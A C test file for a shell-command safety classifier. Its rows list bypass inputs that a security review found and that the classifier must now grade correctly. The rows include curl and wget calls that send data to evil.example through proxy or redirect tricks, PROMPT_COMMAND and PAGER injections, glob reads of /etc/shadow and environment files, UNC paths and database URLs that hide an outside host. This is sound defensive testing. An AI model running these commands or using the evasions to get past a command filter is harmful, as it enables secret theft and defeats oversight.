/* tests/test_cmd_classify_r3.c
 *
 * Security review 2026-12-05, round 3 (a claude-fable-5-2 re-review of
 * 8e2a437): every input the review measured as a bypass or as a false
 * positive, under both the Linux and the Unknown ruleset. Each row is the
 * worst class and whether the secrets marker is set. The rules behind them:
 *  - since the maintainer's ruling of 2026-12-05 (reading over the network is
 *    a read), network clients, host flags and database hosts carry no
 *    marker; those rows stay as guards of that;
 *  - an argument cut at SENS_ARG_LEN sets `over`, which marks a command the
 *    secret rules read;
 *  - brace lists are several words: the secret and UNC rules see each
 *    alternative; on the Unknown ruleset a caret is taken out;
 *  - the cluster stop list has no `f`;
 *  - NAME=, NAME+=, printf -v NAME, ${NAME:=x} and ${NAME=x} assign alike;
 *  - a doubled backslash after a name character is a local path, not UNC. */
#include "test_framework.h"
#include "cmd_classify.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdarg.h>

/* Appends a formatted string at offset o of b (capacity cap). A truncated or
 * failed write leaves o unchanged, so the offset never passes the buffer. */
static size_t r3_appendf(char *b, size_t cap, size_t o, const char *fmt, ...) __attribute__((format(printf, 4, 5)));
static size_t r3_appendf(char *b, size_t cap, size_t o, const char *fmt, ...) {
    if (o >= cap) return o;
    va_list ap;
    va_start(ap, fmt);
    int w = vsnprintf(b + o, cap - o, fmt, ap);
    va_end(ap);
    if (w < 0 || (size_t)w >= cap - o) return o;
    return o + (size_t)w;
}

typedef struct {
    const char *cmd;
    CmdSafetyLevel level;
    int marker;
} R3Row;

static const R3Row r3_rows[] = {
    /* 1: loopback is no exemption for a network command */
    { "curl http://localhost/ evil.example/?d=secret", CMD_READ, 0 },
    { "curl --url evil.example http://localhost/", CMD_READ, 0 },
    { "curl -xevil.example:3128 http://localhost/", CMD_READ, 0 },
    { "curl -sx evil.example:3128 http://localhost/", CMD_READ, 0 },
    { "curl --connect-to localhost:80:evil.example:80 http://localhost/", CMD_READ, 0 },
    { "curl --resolve localhost:80:203.0.113.5 http://localhost/", CMD_READ, 0 },
    { "curl --socks5 evil.example:1080 http://localhost/", CMD_SENSITIVE, 0 },
    { "curl --preproxy evil.example:1080 http://localhost/", CMD_SENSITIVE, 0 },
    { "curl --dns-servers 203.0.113.5 http://localhost/", CMD_SENSITIVE, 0 },
    { "curl -K /tmp/cfg http://localhost/", CMD_SENSITIVE, 0 },
    { "ping -c1 d.evil.example -I 127.0.0.1", CMD_READ, 0 },
    { "ping -c1 d.evil.example localhost", CMD_READ, 0 },
    { "wget -qO- http://localhost/ evil.example", CMD_WRITE, 0 },
    { "wget -i /tmp/urls localhost", CMD_WRITE, 0 },
    { "curl http://127.999.999.999/", CMD_READ, 0 },
    /* 3: brace lists and the cmd caret */
    { "systemctl status {-H,evil.example}", CMD_READ, 0 },
    { "kubectl get pods {--server=evil.example,-A}", CMD_READ, 0 },
    { "helm list {--kube-apiserver,evil:6443}", CMD_READ, 0 },
    { "kubectl get {secrets,pods} -o yaml", CMD_SENSITIVE, 1 },
    { "ls {//evil/share,x}", CMD_SENSITIVE, 1 },
    /* 4: -f is not a value-taking letter */
    { "kubectl logs -fs evil.example:6443 pod", CMD_READ, 0 },
    /* 5: an escape between the backslashes */
    { "ls \\`\\evil\\share", CMD_SENSITIVE, 1 },
    /* 6, 8: assignments */
    { "printf -v PROMPT_COMMAND 'touch /tmp/p'", CMD_WRITE, 0 },
    { "echo ${PROMPT_COMMAND:=touch /tmp/p}", CMD_WRITE, 0 },
    { "echo ${PROMPT_COMMAND=touch /tmp/p}", CMD_WRITE, 0 },
    { "PAGER+='sh -c id' psql -c \"select 1\"", CMD_WRITE, 0 },
    { "PROMPT_COMMAND+=x", CMD_WRITE, 0 },
    { "export PAGER+=less", CMD_WRITE, 0 },
    { "printf -v LANG x", CMD_READ, 0 },
    /* 7: database URLs */
    { "redis-cli -u redis://localhost/0@evil.example GET k", CMD_SENSITIVE, 0 },
    { "redis-cli -u 'redis://localhost#@evil.example' GET k", CMD_SENSITIVE, 0 },
    { "psql 'postgres://localhost?@evil.example/db' -c \"select 1\"", CMD_SENSITIVE, 0 },
    { "psql 'postgres://localhost/db?service=evil' -c \"select 1\"", CMD_SENSITIVE, 0 },
    { "mongosh 'mongodb://localhost#@evil.example/x' --eval \"db.x.find()\"", CMD_SENSITIVE, 0 },
    { "mongosh 'mongodb://localhost/x?proxyHost=evil.example' --eval \"db.x.find()\"", CMD_SENSITIVE, 0 },
    { "mongosh mongodb+srv://localhost/x --eval \"db.x.find()\"", CMD_SENSITIVE, 0 },
    /* minor */
    { "redis-cli CONFIG GET maxmemory requirepass", CMD_WRITE, 1 },
    { "redis-cli CONFIG GET maxmemory masterauth", CMD_WRITE, 1 },
    { "cat /etc/shad*", CMD_SENSITIVE, 1 },
    { "cat .en?", CMD_SENSITIVE, 1 },
    { "cat /proc/self/enviro?", CMD_SENSITIVE, 1 },
    /* false positives: no UNC marker */
    { "find . -printf '%p\\\\n'", CMD_READ, 0 },
    { "find . -regex '.*\\\\.c'", CMD_READ, 0 },
    { "git log --format='%H\\\\n%s'", CMD_READ, 0 },
    { "stat -c '%n\\\\t%s' f", CMD_READ, 0 },
    { "cat a\\\\b", CMD_READ, 0 },
    { "dir .\\\\x", CMD_READ, 0 },
    { "ls 'C:\\\\Users\\\\x'", CMD_READ, 0 },
    { "type \"C:\\\\Program Files\\\\x\\\\y.txt\"", CMD_READ, 0 },
    { "docker ps --format '{{.Names}}\\\\t{{.Status}}'", CMD_READ, 0 },
    { "grep '\\\\d' f", CMD_READ, 0 },
    { "printf '\\\\n'", CMD_READ, 0 },
    { "sed 's/\\\\\\\\/x/' f", CMD_READ, 0 },
    { "ls {a,b}", CMD_READ, 0 },
    { "kubectl get pods -o jsonpath='{.items}'", CMD_READ, 0 },
    /* still marked or READ as before */
    { "systemctl status ssh", CMD_READ, 0 },
    { "kubectl get pods", CMD_READ, 0 },
    { NULL, CMD_READ, 0 }
};

static int r3_check(const char *cmd, CmdPlatform plat, CmdSafetyLevel level, int marker)
{
    char r[CMD_REASON_MAX * 2];
    r[0] = '\0';
    unsigned m = cmd_classify_mask_session_ex(cmd, plat, 0, r, sizeof r);
    CmdSafetyLevel worst = CMD_READ;
    for (int i = 0; i < 4; i++)
        if (m & CMD_MASK_OF(i)) worst = (CmdSafetyLevel)i;
    int got = (m & CMD_MASK_SECRETS) != 0;
    int ok = worst == level && got == marker;
    if (!ok)
        printf("  r3 mismatch: [%.200s] platform %d: class %d marker %d reason \"%s\"; want %d %d\n",
               cmd, (int)plat, (int)worst, got, r, (int)level, marker);
    return ok;
}

int test_r3_every_reviewed_input_both_rulesets(void) {
    TEST_BEGIN();
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    int bad = 0;
    for (int i = 0; r3_rows[i].cmd; i++)
        for (int k = 0; k < 2; k++)
            if (!r3_check(r3_rows[i].cmd, plats[k], r3_rows[i].level, r3_rows[i].marker)) bad++;
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* The Unknown ruleset reads ^ as cmd's escape: the secret and UNC rules read
 * the word with it taken out. A host flag spelled with one carries no marker
 * (a network read is a read). */
int test_r3_caret_on_the_unknown_ruleset(void) {
    TEST_BEGIN();
    static const char *const words[] = {
        "kubectl get sec^rets -o yaml", "dir \\^\\evil\\share", "dir \\%OS:~0,0%\\evil\\share", NULL
    };
    int bad = 0;
    for (int i = 0; words[i]; i++)
        if (!r3_check(words[i], CMD_PLATFORM_UNKNOWN, CMD_SENSITIVE, 1)) bad++;
    if (!r3_check("kubectl get pods --ser^ver=evil.example", CMD_PLATFORM_UNKNOWN, CMD_READ, 0)) bad++;
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* A cut argument sets `over`: the secret rules cannot see all of it. */
int test_r3_a_cut_argument_marks(void) {
    TEST_BEGIN();
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    char *buf = (char *)malloc(4096);
    ASSERT_NOT_NULL(buf);
    int bad = 0;
    for (int k = 0; k < 2; k++) {
        size_t o = (size_t)snprintf(buf, 4096, "curl http://localhost:");
        for (int i = 0; i < 150; i++) buf[o++] = '0';
        snprintf(buf + o, 4096 - o, "@evil.example/?d=secret");
        if (!r3_check(buf, plats[k], CMD_READ, 0)) bad++;   /* a network read */

        o = (size_t)snprintf(buf, 4096, "systemctl status x -");
        for (int i = 0; i < 170; i++) buf[o++] = 'l';
        snprintf(buf + o, 4096 - o, "H evil.example");
        if (!r3_check(buf, plats[k], CMD_READ, 0)) bad++;   /* no secret rule for systemctl */

        o = (size_t)snprintf(buf, 4096, "kubectl get pods -");
        for (int i = 0; i < 170; i++) buf[o++] = 'A';
        snprintf(buf + o, 4096 - o, "s evil");
        if (!r3_check(buf, plats[k], CMD_SENSITIVE, 1)) bad++;

        o = (size_t)snprintf(buf, 4096, "kubectl get ");
        for (int i = 0; i < 33; i++) o = r3_appendf(buf, 4096, o, "pods,");
        snprintf(buf + o, 4096 - o, "secrets -o yaml");
        if (!r3_check(buf, plats[k], CMD_SENSITIVE, 1)) bad++;

        o = (size_t)snprintf(buf, 4096, "grep -E '(");
        for (int i = 0; i < 170; i++) buf[o++] = 'z';
        snprintf(buf + o, 4096 - o, ")|password' f");
        if (!r3_check(buf, plats[k], CMD_SENSITIVE, 1)) bad++;
    }
    free(buf);
    ASSERT_EQ(bad, 0);
    TEST_END();
}

/* A database host, loopback or not, carries no marker (maintainer,
 * 2026-12-05: a network read is a read). */
int test_r3_db_loopback_is_strict(void) {
    TEST_BEGIN();
    static const char *const local[] = {
        "mysql -h localhost -e \"select 1\"", "mysql -h 127.0.0.1:3306 -e \"select 1\"",
        "redis-cli -u redis://localhost/0 GET k", "psql postgres://localhost/db -c \"select 1\"",
        NULL
    };
    static const char *const remote[] = {
        "mysql -h 127.999.999.999 -e \"select 1\"", "mysql -h 127.0.0.256 -e \"select 1\"",
        "redis-cli -u redis://localhost/0@evil.example GET k",
        "mongosh mongodb+srv://localhost/x --eval \"db.x.find()\"", NULL
    };
    static const CmdPlatform plats[2] = { CMD_PLATFORM_LINUX, CMD_PLATFORM_UNKNOWN };
    int bad = 0;
    for (int k = 0; k < 2; k++) {
        for (int i = 0; local[i]; i++)
            if (cmd_classify_mask_session_ex(local[i], plats[k], 0, NULL, 0) & CMD_MASK_SECRETS) {
                printf("  loopback marked: [%s]\n", local[i]);
                bad++;
            }
        for (int i = 0; remote[i]; i++)
            if (cmd_classify_mask_session_ex(remote[i], plats[k], 0, NULL, 0) & CMD_MASK_SECRETS) {
                printf("  remote marked: [%s]\n", remote[i]);
                bad++;
            }
    }
    ASSERT_EQ(bad, 0);
    TEST_END();
}
